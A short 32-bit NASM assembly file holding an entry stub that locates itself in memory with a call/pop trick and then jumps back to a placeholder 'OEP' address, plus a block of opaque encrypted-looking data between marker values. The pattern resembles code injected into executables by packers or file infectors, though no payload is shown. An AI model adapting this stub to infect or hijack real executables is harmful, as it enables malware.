BITS 32
default abs

global _start

%define OEP_DELTA     0xDEADBEEF

section .text
_start:
    push edx
    cld

    call .anchor
.anchor:
    pop  ebp
    sub  ebp, (.anchor - _start)

    pop  edx
    db   0xE9
    dd   OEP_DELTA

section .rodata
msg_start:
    dd 0x73377337
msg:
    dd 0x43e3a1ab, 0x978dcb84, 0xe9f64b91, 0x6d73948f, 0x208e12ef, 0x99ed5f81, 0x59fb9039, 0xc1fe5e45, 0xfe809f4f, 0x22a1bf74, 0xfee64cdd, 0x98a71ad7, 0xe021b8c5, 0xa3a8383f
msg_end:
    dd 0x37733773
msg_len equ $ - msg